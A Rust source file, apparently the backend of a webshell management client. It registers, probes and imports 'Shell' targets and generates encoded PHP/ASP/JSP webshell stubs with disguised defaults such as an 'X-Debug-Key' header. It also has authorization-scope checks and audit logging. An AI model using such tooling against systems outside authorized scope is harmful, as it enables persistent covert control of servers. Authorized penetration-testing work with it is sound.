use base64::Engine;
use std::io::Write;
use std::sync::Arc;
use tauri::{AppHandle, Emitter, Manager, State};
use url::Url;

use dosword_sdk::domain::{
    AppSettings, AuditFilter, AuditPage, CommandOutput, ConnectResult, CreateShell,
    CreateWorkspace, Dashboard, DbConnection, DbProbeResult, DbQueryResult, DirListing, FileChunk,
    FileContent, GenerateShellResult, HttpSendResult, ImportResult, MemoryShell,
    MemshellCapability, PlaybookReport, ProbeResult, ProtocolMeta, ProxyTestResult, RequestRecord,
    SessionInfo, ShellPage, ShellProfile, ShellQuery, ShellSummary, TransferOutcome, UpdateShell,
    UpdateWorkspace, Workspace,
};
use dosword_sdk::encoder::{EncoderRegistry, STUB_LANGUAGES};
use dosword_sdk::plugin::FeaturePlugin;
use dosword_sdk::{PluginManifest, Protocol, ProtocolError, SessionState};

use crate::auth;
use crate::policy;
use crate::{AppState, DownloadCheckpoint, UploadCheckpoint};

/// 读取当前生效设置（含 CLI `--proxy` 等运行期覆盖）。
pub(crate) fn current_settings(state: &AppState) -> Result<AppSettings, String> {
    let stored = state
        .database
        .lock()
        .map_err(|_| "数据库锁异常".to_string())?
        .get_settings()
        .map_err(|error| error.to_string())?;
    Ok(state.effective_settings(stored))
}

/// 插件启用/禁用门禁：**GUI / MCP / Playbook 三条执行路径同源判定**。
///
/// 此前「禁用」只在前端把插件从列表里过滤掉，后端没有任何概念 —— MCP 工具与
/// Playbook 照样能调用被禁用的插件，等于没禁。现在三处都过这一道。
pub(crate) fn ensure_plugin_enabled(settings: &AppSettings, plugin_id: &str) -> Result<(), String> {
    if settings.disabled_plugins.iter().any(|id| id == plugin_id) {
        return Err(format!(
            "功能插件 {plugin_id} 已在设置中禁用（设置 → 插件）；启用后才能执行"
        ));
    }
    Ok(())
}

fn validate_text(value: &str, field: &str) -> Result<(), String> {
    if value.trim().is_empty() {
        Err(format!("{field} 不能为空"))
    } else {
        Ok(())
    }
}

/// 按**字符**截断（不是字节）：`str::len()` 是字节数，`&s[..64]` 会落在多字节
/// 字符中间并 panic——release 构建 `panic = "abort"`（Cargo.toml）会终止整个
/// 进程并丢失全部活动会话。超出时追加省略号。
fn truncate_chars(value: &str, max_chars: usize) -> String {
    let mut chars = value.chars();
    let head: String = chars.by_ref().take(max_chars).collect();
    if chars.next().is_some() {
        format!("{head}…")
    } else {
        head
    }
}

/// base64 载荷切片：非 ASCII 输入按字节边界切会 panic，这里返回显式错误。
fn base64_slice(value: &str, start: usize, end: usize) -> Result<&str, String> {
    value
        .get(start..end)
        .ok_or_else(|| "文件内容不是合法 Base64（含非 ASCII 字符）".to_string())
}

/// 审计用 URL：去掉 query 与 fragment（可能含密码 / token），只留 scheme://host/path。
fn redact_url(value: &str) -> String {
    match Url::parse(value) {
        Ok(mut url) => {
            url.set_query(None);
            url.set_fragment(None);
            url.to_string()
        }
        Err(_) => value.to_string(),
    }
}

/// 解析并验证 Shell 的 endpoint。
fn parse_endpoint(endpoint: &str) -> Result<Url, String> {
    Url::parse(endpoint).map_err(|_| "Endpoint 必须是有效 URL".to_string())
}

// --- 通用辅助：锁内取数，锁外网络 ---

/// 命令统一调度：把同步命令体放到阻塞线程池执行，避免主线程冻结。
/// 命令层因此可以自由持有 `std::sync::Mutex` 而不会跨越 await。
async fn blocking<T, F>(app: AppHandle, f: F) -> Result<T, String>
where
    T: Send + 'static,
    F: FnOnce(&AppState) -> Result<T, String> + Send + 'static,
{
    tauri::async_runtime::spawn_blocking(move || {
        let state = app.state::<AppState>();
        f(&state)
    })
    .await
    .map_err(|error| format!("任务调度失败：{error}"))?
}

/// 读取 Shell 配置与全局设置（锁内完成，不跨网络）。
fn load_shell_and_settings(
    state: &AppState,
    shell_id: &str,
) -> Result<(ShellProfile, AppSettings), String> {
    let database = state
        .database
        .lock()
        .map_err(|_| "数据库锁异常".to_string())?;
    let shell = database
        .shell(shell_id)
        .map_err(|error| error.to_string())?
        .ok_or_else(|| "Shell 不存在".to_string())?;
    let settings = database.get_settings().map_err(|error| error.to_string())?;
    // CLI 运行期覆盖（--proxy/--timeout/--tls-verify）只在本次进程生效
    let settings = state.effective_settings(settings);
    Ok((shell, settings))
}

/// 审计辅助：成功/失败事件落库（失败审计吞掉写库错误，不掩盖原始错误）。
fn audit(
    state: &AppState,
    workspace_id: &str,
    shell_id: Option<&str>,
    action: &str,
    outcome: &str,
    detail: &str,
) {
    let _ = state
        .database
        .lock()
        .map_err(|_| "数据库锁异常".to_string())
        .and_then(|database| {
            database
                .record_audit(Some(workspace_id), shell_id, action, outcome, detail)
                .map_err(|error| error.to_string())
        });
}

/// 审计失败并把协议错误转成 String。
fn audit_fail(
    state: &AppState,
    shell: &ShellProfile,
    action: &str,
    error: ProtocolError,
) -> String {
    let message = error.to_string();
    audit(
        state,
        &shell.workspace_id,
        Some(&shell.id),
        action,
        "error",
        &message,
    );
    message
}

/// 对真实网络协议做完整授权检查；Mock 协议直接放行。
/// 返回校验方式说明（供审计追溯）。
fn require_authorized_for(
    state: &AppState,
    shell: &ShellProfile,
    settings: &AppSettings,
) -> Result<String, String> {
    let protocol = state
        .protocols
        .get(&shell.protocol_id)
        .ok_or_else(|| format!("未知协议：{}", shell.protocol_id))?;
    if protocol.requires_network() {
        if !settings.http_enabled {
            return Err("真实网络协议未启用：请先在「设置」中开启并确认授权声明".into());
        }
        let database = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?;
        auth::require_authorized(&database, shell)
    } else {
        Ok("Mock 协议（本地）".to_string())
    }
}

// --- 基础 CRUD ---

#[tauri::command]
pub async fn dashboard(app: AppHandle) -> Result<Dashboard, String> {
    blocking(app, move |state| {
        state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .dashboard()
            .map_err(|error| error.to_string())
    })
    .await
}

/// 取单个 Shell 的完整配置（含连接密码）——编辑表单用。
///
/// 列表接口只发精简视图（[`ShellSummary`]，无密码），需要完整配置时按 id 取单个：
/// 看板、选择器都不再为了「编辑一个 Shell」或「渲染一行」拉全量配置。
#[tauri::command]
pub async fn get_shell(shell_id: String, app: AppHandle) -> Result<Option<ShellProfile>, String> {
    blocking(app, move |state| {
        state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .shell(&shell_id)
            .map_err(|error| error.to_string())
    })
    .await
}

/// Shell 精简列表（不含密码）：目标选择器用。
#[tauri::command]
pub async fn list_shell_summaries(app: AppHandle) -> Result<Vec<ShellSummary>, String> {
    blocking(app, move |state| {
        let shells = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .list_shells()
            .map_err(|error| error.to_string())?;
        Ok(shells.iter().map(ShellSummary::from).collect())
    })
    .await
}

/// Shell 库分页查询（服务端过滤 + 稳定排序）。返回当页精简视图与总数。
#[tauri::command]
pub async fn query_shells(query: ShellQuery, app: AppHandle) -> Result<ShellPage, String> {
    blocking(app, move |state| {
        let (total, shells) = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .query_shells(&query)
            .map_err(|error| error.to_string())?;
        Ok(ShellPage {
            items: shells.iter().map(ShellSummary::from).collect(),
            total,
        })
    })
    .await
}

#[tauri::command]
pub async fn create_workspace(input: CreateWorkspace, app: AppHandle) -> Result<Workspace, String> {
    blocking(app, move |state| {
        validate_text(&input.name, "名称")?;
        validate_text(&input.authorization_scope, "授权范围")?;
        state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .create_workspace(input)
            .map_err(|error| error.to_string())
    })
    .await
}

#[tauri::command]
pub async fn create_shell(input: CreateShell, app: AppHandle) -> Result<ShellProfile, String> {
    blocking(app, move |state| {
        validate_text(&input.name, "名称")?;
        validate_text(&input.workspace_id, "Workspace")?;
        if let Some(params) = input.protocol_params.as_deref() {
            validate_protocol_params(params)?;
        }
        let endpoint = parse_endpoint(&input.endpoint)?;

        let protocol = state
            .protocols
            .get(&input.protocol_id)
            .ok_or_else(|| format!("未知协议：{}", input.protocol_id))?;

        // 安全门：真实网络协议必须全局开启 + 授权范围覆盖 + 勾选确认
        if protocol.requires_network() {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            let settings = database.get_settings().map_err(|error| error.to_string())?;
            if !settings.http_enabled {
                return Err("真实网络协议未启用：请先在「设置」中开启并确认授权声明".into());
            }
            let workspace = database
                .workspace(&input.workspace_id)
                .map_err(|error| error.to_string())?
                .ok_or_else(|| "Workspace 不存在".to_string())?;
            auth::check_workspace_authorized(Some(&workspace))?;
            let (allowed, _reason) = auth::scope_allows(&workspace.authorization_scope, &endpoint);
            if !allowed {
                return Err("目标不在 Workspace 授权范围内，请检查授权范围或端点地址".into());
            }
            if !input.confirm_network {
                return Err("请勾选「我已确认目标位于授权范围内」后再登记 Shell".into());
            }
        }

        let profile = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .create_shell(input, protocol.id())
            .map_err(|error| error.to_string())?;
        audit(
            state,
            &profile.workspace_id,
            Some(&profile.id),
            "shell.create",
            "success",
            &format!(
                "登记 Shell：{}（协议 {}）",
                profile.endpoint, profile.protocol_id
            ),
        );
        Ok(profile)
    })
    .await
}

#[tauri::command]
pub async fn update_workspace(input: UpdateWorkspace, app: AppHandle) -> Result<Workspace, String> {
    blocking(app, move |state| {
        validate_text(&input.name, "名称")?;
        validate_text(&input.authorization_scope, "授权范围")?;
        let (workspace, scope_changed) = {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            let previous = database
                .workspace(&input.id)
                .map_err(|error| error.to_string())?
                .ok_or_else(|| "Workspace 不存在".to_string())?;
            let updated = database
                .update_workspace(&input)
                .map_err(|error| error.to_string())?;
            let changed = previous.authorization_scope != updated.authorization_scope;
            (updated, changed)
        };
        // S7：授权范围收窄后，该 Workspace 的活跃会话全部失效（断开 + 级联清理 PTY）
        if scope_changed {
            let removed = state
                .sessions
                .lock()
                .map_err(|_| "会话锁异常".to_string())?
                .remove_by_workspace(&workspace.id);
            for session_id in removed {
                state.ptys.close_for_session(&session_id);
            }
        } else if let Ok(mut sessions) = state.sessions.lock() {
            // 仅过期时间变化：失效快照（下次复查回退查库）
            sessions.invalidate_workspace_expiry(&workspace.id);
        }
        audit(
            state,
            &workspace.id,
            None,
            "workspace.update",
            "success",
            &format!(
                "更新 Workspace：{}（范围 {}）",
                workspace.name, workspace.authorization_scope
            ),
        );
        Ok(workspace)
    })
    .await
}

#[tauri::command]
pub async fn delete_workspace(workspace_id: String, app: AppHandle) -> Result<(), String> {
    blocking(app, move |state| {
        let name = {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            let workspace = database
                .workspace(&workspace_id)
                .map_err(|error| error.to_string())?
                .ok_or_else(|| "Workspace 不存在".to_string())?;
            database
                .delete_workspace(&workspace_id)
                .map_err(|error| error.to_string())?;
            workspace.name
        };
        // 清理该 Workspace 下的全部活跃会话（级联清理 PTY 流）
        let removed = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?
            .remove_by_workspace(&workspace_id);
        for session_id in removed {
            state.ptys.close_for_session(&session_id);
        }
        audit(
            state,
            &workspace_id,
            None,
            "workspace.delete",
            "success",
            &format!("删除 Workspace：{name}"),
        );
        Ok(())
    })
    .await
}

/// 校验协议参数 JSON（编码方式 / session 开关都在这里）。
///
/// 关键点：**未注册的 encoder id 在保存时就拒绝**。`encoder_for` 在连接时也会报错，
/// 但那时用户已经在「连接失败」上排查，而且错误发生在一次网络往返之后；
/// 与 `generate_shell` 的严格校验保持一致（它同样拒绝未知 id）。
fn validate_protocol_params(params: &str) -> Result<(), String> {
    let value: serde_json::Value =
        serde_json::from_str(params).map_err(|error| format!("协议参数不是合法 JSON：{error}"))?;
    let Some(object) = value.as_object() else {
        return Err("协议参数必须是 JSON 对象".to_string());
    };
    if let Some(encoder) = object.get("encoder").and_then(|item| item.as_str())
        && EncoderRegistry::global().get(encoder).is_none()
    {
        return Err(format!("未注册的编码方式：{encoder}"));
    }
    if let Some(session) = object.get("session")
        && !session.is_boolean()
    {
        return Err("协议参数 session 必须是布尔值".to_string());
    }
    // 传输形态（W2）：参数名 / 头名 / 查询串 / 填充长度在保存时就校验，
    // 避免把「连不上的配置」留到连接时才暴露（头名同时防 CRLF 注入）
    crate::protocol::php::TransportProfile::from_protocol_params(params)
        .map_err(|error| error.to_string())?;
    Ok(())
}

#[tauri::command]
pub async fn update_shell(input: UpdateShell, app: AppHandle) -> Result<ShellProfile, String> {
    blocking(app, move |state| {
        validate_text(&input.name, "名称")?;
        if let Some(params) = input.protocol_params.as_deref() {
            validate_protocol_params(params)?;
        }
        let previous = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .shell(&input.id)
            .map_err(|error| error.to_string())?
            .ok_or_else(|| "Shell 不存在".to_string())?;

        // 端点变更时重跑授权范围校验（真实网络协议）
        if previous.endpoint != input.endpoint {
            let endpoint = parse_endpoint(&input.endpoint)?;
            let protocol = state
                .protocols
                .get(&previous.protocol_id)
                .ok_or_else(|| format!("未知协议：{}", previous.protocol_id))?;
            if protocol.requires_network() {
                let database = state
                    .database
                    .lock()
                    .map_err(|_| "数据库锁异常".to_string())?;
                let settings = database.get_settings().map_err(|error| error.to_string())?;
                if !settings.http_enabled {
                    return Err("真实网络协议未启用：请先在「设置」中开启并确认授权声明".into());
                }
                let workspace = database
                    .workspace(&previous.workspace_id)
                    .map_err(|error| error.to_string())?
                    .ok_or_else(|| "Workspace 不存在".to_string())?;
                auth::check_workspace_authorized(Some(&workspace))?;
                let (allowed, _reason) =
                    auth::scope_allows(&workspace.authorization_scope, &endpoint);
                if !allowed {
                    return Err("目标不在 Workspace 授权范围内，请检查授权范围或端点地址".into());
                }
            }
        }

        let profile = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .update_shell(&input)
            .map_err(|error| error.to_string())?;
        // 协议参数变化要显式记审计：编码方式/session 开关决定用哪条通道，
        // 改错会让 Shell 直接连不上（且生成器里的 stub 必须与之一致）
        let params_changed = previous.protocol_params != profile.protocol_params;
        audit(
            state,
            &profile.workspace_id,
            Some(&profile.id),
            "shell.update",
            "success",
            &format!(
                "更新 Shell：{} → {}{}",
                previous.endpoint,
                profile.endpoint,
                if params_changed {
                    format!(
                        "（协议参数 {} → {}）",
                        previous.protocol_params, profile.protocol_params
                    )
                } else {
                    String::new()
                }
            ),
        );
        // P6：更新后失效会话上下文缓存（下次使用重查）
        if let Ok(mut sessions) = state.sessions.lock() {
            sessions.invalidate_context(&profile.id);
        }
        Ok(profile)
    })
    .await
}

#[tauri::command]
pub async fn delete_shell(shell_id: String, app: AppHandle) -> Result<(), String> {
    blocking(app, move |state| {
        let (workspace_id, endpoint) = {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            let shell = database
                .shell(&shell_id)
                .map_err(|error| error.to_string())?
                .ok_or_else(|| "Shell 不存在".to_string())?;
            database
                .delete_shell(&shell_id)
                .map_err(|error| error.to_string())?;
            (shell.workspace_id, shell.endpoint)
        };
        // 清理该 Shell 的活跃会话（级联清理 PTY 流）
        let removed = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?
            .remove_by_profile(&shell_id);
        for session_id in removed {
            state.ptys.close_for_session(&session_id);
        }
        audit(
            state,
            &workspace_id,
            None,
            "shell.delete",
            "success",
            &format!("删除 Shell：{endpoint}"),
        );
        Ok(())
    })
    .await
}

/// 登记前连通性测试：用表单中的临时配置（不落库）对目标执行一次探测。
///
/// 真实网络协议同样受授权范围约束（联合范围，`allow_unscoped` 显式覆盖）。
#[tauri::command]
pub async fn test_connection(
    endpoint: String,
    password: String,
    protocol_id: String,
    protocol_params: Option<String>,
    runtime: Option<String>,
    allow_unscoped: Option<bool>,
    app: AppHandle,
) -> Result<ProbeResult, String> {
    blocking(app, move |state| {
        test_connection_impl(
            state,
            &endpoint,
            &password,
            &protocol_id,
            protocol_params.as_deref(),
            runtime.as_deref(),
            allow_unscoped.unwrap_or(false),
        )
    })
    .await
}

fn test_connection_impl(
    state: &AppState,
    endpoint: &str,
    password: &str,
    protocol_id: &str,
    protocol_params: Option<&str>,
    runtime: Option<&str>,
    allow_unscoped: bool,
) -> Result<ProbeResult, String> {
    let settings = state
        .database
        .lock()
        .map_err(|_| "数据库锁异常".to_string())?
        .get_settings()
        .map_err(|error| error.to_string())?;
    let protocol = state
        .protocols
        .get(protocol_id)
        .ok_or_else(|| format!("未知协议：{protocol_id}"))?;
    if protocol.requires_network() && !settings.http_enabled {
        return Err("真实网络协议尚未在「设置」中开启授权声明".to_string());
    }
    parse_endpoint(endpoint)?;
    validate_text(password, "连接密码")?;
    if let Some(params) = protocol_params {
        validate_protocol_params(params)?;
    }
    if protocol.requires_network() {
        let scope_result = {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            auth::require_in_any_scope(&database, endpoint)
        };
        match scope_result {
            Ok(reason) => {
                audit(
                    state,
                    "system",
                    None,
                    "shell.test_connection",
                    "success",
                    &format!("{endpoint}（{reason}）"),
                );
            }
            Err(error) if allow_unscoped => {
                audit(
                    state,
                    "system",
                    None,
                    "shell.test_connection",
                    "override",
                    &format!("{endpoint}（{error}；用户显式覆盖授权范围）"),
                );
            }
            Err(error) => {
                return Err(format!(
                    "{error}：请先把目标登记到某个 Workspace 的授权范围，\
                     或勾选「允许未授权范围目标」（会记入审计）"
                ));
            }
        }
    }
    let profile = ShellProfile {
        id: String::new(),
        workspace_id: String::new(),
        name: "连接测试".into(),
        endpoint: endpoint.to_string(),
        runtime: runtime.unwrap_or("php").to_string(),
        protocol_id: protocol_id.to_string(),
        password: password.to_string(),
        protocol_params: protocol_params.unwrap_or("{}").to_string(),
        authorization_ack: true,
        status: String::new(),
        last_connected_at: None,
        created_at: String::new(),
        tags: Vec::new(),
    };
    protocol
        .probe(&profile, &settings)
        .map_err(|error| format!("连接失败：{error}"))
}

#[tauri::command]
pub async fn probe_shell(shell_id: String, app: AppHandle) -> Result<ProbeResult, String> {
    blocking(app, move |state| {
        let (shell, settings) = load_shell_and_settings(state, &shell_id)?;
        let _auth_reason = require_authorized_for(state, &shell, &settings)?;

        let protocol = state
            .protocols
            .get(&shell.protocol_id)
            .ok_or_else(|| format!("未知协议：{}", shell.protocol_id))?;

        let result = protocol.probe(&shell, &settings).map_err(|error| {
            // 失败也更新状态并记录审计
            let _ = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())
                .and_then(|mut database| {
                    database
                        .record_probe(&shell, "error", &error.to_string())
                        .map_err(|db_error| db_error.to_string())
                });
            audit_fail(state, &shell, "shell.probe", error)
        })?;

        state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .record_probe(&shell, "online", &result.message)
            .map_err(|error| error.to_string())?;
        audit(
            state,
            &shell.workspace_id,
            Some(&shell.id),
            "shell.probe",
            "success",
            &result.message,
        );
        // P2：探活成功同样刷新 T0 画像
        if let Err(error) =
            crate::profile::record_t0(state, &shell.id, &shell.endpoint, &shell.runtime, &result)
        {
            eprintln!("[profile] T0 防御画像记录失败：{error}");
        }
        Ok(result)
    })
    .await
}

// --- 设置 ---

/// 生成服务端 Webshell stub（本地生成，不产生网络流量）。
/// `language` 白名单：php / asp / aspx / jsp；`encoder_id`：xor_base64 / base64。
#[tauri::command]
#[allow(clippy::too_many_arguments)] // Tauri IPC 参数是扁平命名参数，无法收进结构体
pub async fn generate_shell(
    language: String,
    encoder_id: String,
    password: String,
    session: bool,
    salted: bool,
    // W2 传输形态：请求参数名 / 鉴权头名（仅 NATIVE 系列烘焙进 stub；None = 历史默认）
    param: Option<String>,
    header: Option<String>,
    app: AppHandle,
) -> Result<GenerateShellResult, String> {
    blocking(app, move |state| {
        if !STUB_LANGUAGES.contains(&language.as_str()) {
            return Err(format!(
                "不支持的语言：{language}（支持 {}）",
                STUB_LANGUAGES.join(" / ")
            ));
        }
        let encoder = EncoderRegistry::global()
            .get(&encoder_id)
            .ok_or_else(|| format!("未知编码器：{encoder_id}"))?;
        // 加盐派生：stub 用 `salt:password` 派生密钥与鉴权令牌；
        // 客户端登记 Shell 时需在协议参数里带上同一个盐。
        let salt = if salted {
            Some(uuid::Uuid::new_v4().simple().to_string()[..16].to_string())
        } else {
            None
        };
        let effective = match &salt {
            Some(salt) => format!("{salt}:{password}"),
            None => password.clone(),
        };
        let opts = dosword_sdk::encoder::StubOptions {
            param: param.unwrap_or_else(|| "formData".to_string()),
            header: header.unwrap_or_else(|| "X-Debug-Key".to_string()),
        };
        opts.validate().map_err(|error| error.to_string())?;
        let content = if session {
            // 分阶段载荷读请求体，参数名/头名不生效
            encoder
                .stub_session(&language, &effective)
                .map_err(|error| error.to_string())?
        } else {
            encoder
                .stub_with(&language, &effective, &opts)
                .map_err(|error| error.to_string())?
        };
        let filename = format!("shell_{}_{}.{}", language, encoder_id, language);
        audit(
            state,
            "system",
            None,
            "shell.generate",
            "success",
            &format!("生成 Webshell：{filename}（{} 字节）", content.len()),
        );
        Ok(GenerateShellResult {
            filename,
            content,
            salt,
        })
    })
    .await
}

#[tauri::command]
pub async fn list_encoders(app: AppHandle) -> Vec<(String, String)> {
    blocking(app, |_state| Ok(EncoderRegistry::global().list()))
        .await
        .unwrap_or_default()
}

/// 自动备份：导出全部 Shell 配置到指定目录（带时间戳文件名），返回备份文件路径。
#[tauri::command]
pub async fn backup_shells(backup_dir: String, app: AppHandle) -> Result<String, String> {
    blocking(app, move |state| backup_shells_impl(state, &backup_dir)).await
}

fn backup_shells_impl(state: &AppState, backup_dir: &str) -> Result<String, String> {
    let json = export_shells_impl(state)?;
    let dir = std::path::Path::new(backup_dir);
    std::fs::create_dir_all(dir).map_err(|error| format!("备份目录创建失败：{error}"))?;
    let stamp = chrono::Local::now().format("%Y%m%d-%H%M%S");
    let file = dir.join(format!("dosword-backup-{stamp}.json"));
    std::fs::write(&file, &json).map_err(|error| format!("备份写入失败：{error}"))?;
    Ok(file.to_string_lossy().into_owned())
}

/// 按编码把文本编码为字节（GBK 等浏览器 TextEncoder 不支持的编码）。
#[tauri::command]
pub async fn encode_text(text: String, encoding: String, app: AppHandle) -> Result<String, String> {
    blocking(app, move |_state| encode_text_impl(&text, &encoding)).await
}

fn encode_text_impl(text: &str, encoding: &str) -> Result<String, String> {
    let (bytes, _, had_errors) = match encoding {
        "gbk" => encoding_rs::GBK.encode(text),
        "big5" => encoding_rs::BIG5.encode(text),
        other => return Err(format!("不支持的编码：{other}（支持 gbk / big5）")),
    };
    if had_errors {
        return Err("文本包含无法用该编码表示的字符".to_string());
    }
    Ok(base64::engine::general_purpose::STANDARD.encode(&bytes))
}

/// S4：本地路径安全校验（跨平台）。
///
/// 历史实现只拒绝 `/etc`、`/proc` 等 POSIX 前缀——在 Windows 上
/// `canonicalize()` 返回 `\\?\C:\…`，字符串前缀永不匹配，等于**没有校验**：
/// 被攻破的前端（或恶意插件）可读写任意用户文件（含存明文密码的 SQLite）。
///
/// 现行策略：
/// 1. 必须绝对路径；拒绝 UNC（`\\server\share`）、设备/扩展长度前缀与 ADS（`name:stream`）；
/// 2. 规范化后按**路径组件**比较，拒绝系统目录；
/// 3. 默认只允许用户主目录 / 系统临时目录之内，越界需显式开启
///    `allow_arbitrary_local_paths`（设置 → 安全门禁）。
fn sanitize_local_path(
    state: &AppState,
    path: &str,
    for_write: bool,
) -> Result<std::path::PathBuf, String> {
    let raw = std::path::Path::new(path);
    if !raw.is_absolute() {
        return Err("必须使用绝对路径".to_string());
    }
    let normalized = path.replace('/', "\\");
    if normalized.starts_with("\\\\") || normalized.starts_with("\\?\\") {
        return Err("拒绝 UNC / 设备路径".to_string());
    }
    if let Some(name) = raw.file_name().and_then(|name| name.to_str())
        && name.contains(':')
    {
        return Err("拒绝备用数据流（ADS）路径".to_string());
    }

    let resolved = if for_write {
        let parent = raw.parent().ok_or_else(|| "路径缺少父目录".to_string())?;
        let canon_parent =
            std::fs::canonicalize(parent).map_err(|error| format!("路径无效：{error}"))?;
        canon_parent.join(raw.file_name().unwrap_or_default())
    } else {
        let canonical = std::fs::canonicalize(raw).map_err(|error| format!("路径无效：{error}"))?;
        if !canonical.is_file() {
            return Err("仅支持读取普通文件".to_string());
        }
        canonical
    };

    for denied in denied_local_roots() {
        if resolved.starts_with(&denied) {
            return Err(format!("拒绝访问系统目录：{}", denied.display()));
        }
    }

    let allow_outside = state
        .database
        .lock()
        .map_err(|_| "数据库锁异常".to_string())?
        .get_settings()
        .map_err(|error| error.to_string())?
        .allow_arbitrary_local_paths;
    if !allow_outside {
        let allowed = allowed_local_roots();
        if !allowed.is_empty() && !allowed.iter().any(|root| resolved.starts_with(root)) {
            return Err(format!(
                "路径不在允许范围内（默认仅限用户目录 / 系统临时目录）：{}；\
                 如确需其他目录，请在「设置 → 安全门禁」开启「允许任意本地路径」",
                resolved.display()
            ));
        }
    }
    Ok(resolved)
}

/// 一律拒绝的系统目录（按平台）。
fn denied_local_roots() -> Vec<std::path::PathBuf> {
    #[cfg(windows)]
    {
        let mut roots = Vec::new();
        for key in [
            "SystemRoot",
            "ProgramFiles",
            "ProgramFiles(x86)",
            "ProgramData",
        ] {
            if let Ok(value) = std::env::var(key) {
                roots.push(std::path::PathBuf::from(value));
            }
        }
        roots
    }
    #[cfg(not(windows))]
    {
        [
            "/etc", "/proc", "/sys", "/root", "/boot", "/dev", "/var/lib", "/usr",
        ]
        .iter()
        .map(std::path::PathBuf::from)
        .collect()
    }
}

/// 默认允许的根目录：用户主目录 + 系统临时目录。
fn allowed_local_roots() -> Vec<std::path::PathBuf> {
    let mut roots = Vec::new();
    for key in ["USERPROFILE", "HOME"] {
        if let Ok(value) = std::env::var(key)
            && !value.trim().is_empty()
            && let Ok(canonical) = std::fs::canonicalize(&value)
        {
            roots.push(canonical);
        }
    }
    if let Ok(temp) = std::fs::canonicalize(std::env::temp_dir()) {
        roots.push(temp);
    }
    roots.sort();
    roots.dedup();
    roots
}

#[tauri::command]
pub async fn read_local_file(path: String, app: AppHandle) -> Result<String, String> {
    blocking(app, move |state| {
        let safe = sanitize_local_path(state, &path, false)?;
        // 读取前先看大小：避免把一个 10GB 文件整块读进内存再 base64（×1.33）
        let limit = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .get_settings()
            .map_err(|error| error.to_string())?
            .max_file_size_mb
            .saturating_mul(1024 * 1024);
        if let Ok(metadata) = std::fs::metadata(&safe)
            && metadata.len() > limit
        {
            return Err(format!(
                "本地文件超过大小上限（{}MB），请提高上限或改用命令行导入",
                limit / 1024 / 1024
            ));
        }
        std::fs::read(&safe)
            .map_err(|error| format!("读取本地文件失败：{error}"))
            .map(|bytes| base64::engine::general_purpose::STANDARD.encode(bytes))
    })
    .await
}

/// 导出全部 Shell 配置（JSON 数组，含密码——请妥善保管导出文件）。
#[tauri::command]
pub async fn export_shells(app: AppHandle) -> Result<String, String> {
    // 异步化：原先同步命令在主线程取库锁，Shell 多时导出会卡 UI
    blocking(app, export_shells_impl).await
}

fn export_shells_impl(state: &AppState) -> Result<String, String> {
    let database = state
        .database
        .lock()
        .map_err(|_| "数据库锁异常".to_string())?;
    let shells = database.list_shells().map_err(|error| error.to_string())?;
    serde_json::to_string_pretty(&shells).map_err(|error| error.to_string())
}

/// 批量导入 Shell 配置（JSON 数组）。endpoint 已存在或协议不存在时跳过。
#[tauri::command]
pub async fn import_shells(
    payload: String,
    workspace_id: String,
    app: AppHandle,
) -> Result<ImportResult, String> {
    blocking(app, move |state| {
        import_shells_impl(state, &payload, &workspace_id)
    })
    .await
}

fn import_shells_impl(
    state: &AppState,
    payload: &str,
    workspace_id: &str,
) -> Result<ImportResult, String> {
    let items: Vec<serde_json::Value> =
        serde_json::from_str(payload).map_err(|error| format!("导入文件不是合法 JSON：{error}"))?;

    // 一、短锁读依赖：Workspace（授权范围）+ 已用端点（去重）。
    //    此前整段导入都持着库锁，逐条 create_shell 各自开事务（每条一次 fsync），
    //    导入 100 个 Shell = 100 次提交且全程挡住其他命令。
    let (workspace, mut seen) = {
        let database = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?;
        let workspace = database
            .workspace(workspace_id)
            .map_err(|error| error.to_string())?
            .ok_or_else(|| "目标 Workspace 不存在".to_string())?;
        let seen: std::collections::HashSet<String> = database
            .existing_endpoints()
            .map_err(|error| error.to_string())?
            .into_iter()
            .collect();
        (workspace, seen)
    };

    // 二、**锁外**逐条校验（协议存在 / 网络授权范围 / 去重，含批内重复）
    let mut skipped = 0usize;
    let mut accepted: Vec<(CreateShell, String)> = Vec::new();
    for item in items {
        let endpoint = item
            .get("endpoint")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string();
        let protocol_id = item
            .get("protocol_id")
            .or_else(|| item.get("protocolId"))
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string();
        if endpoint.trim().is_empty()
            || state.protocols.get(&protocol_id).is_none()
            // 同一批里重复出现的 endpoint 也只导入第一个
            || !seen.insert(endpoint.clone())
        {
            skipped += 1;
            continue;
        }
        // S2：真实网络协议的导入项同样受授权范围约束（与 create_shell 门一致）
        let protocol = state.protocols.get(&protocol_id).expect("已确认协议存在");
        if protocol.requires_network() {
            let parsed = match url::Url::parse(&endpoint) {
                Ok(parsed) => parsed,
                Err(_) => {
                    skipped += 1;
                    continue;
                }
            };
            let (allowed, _reason) = auth::scope_allows(&workspace.authorization_scope, &parsed);
            if !allowed {
                skipped += 1;
                continue;
            }
        }
        let name = item
            .get("name")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string();
        let runtime = item
            .get("runtime")
            .and_then(|v| v.as_str())
            .unwrap_or("php")
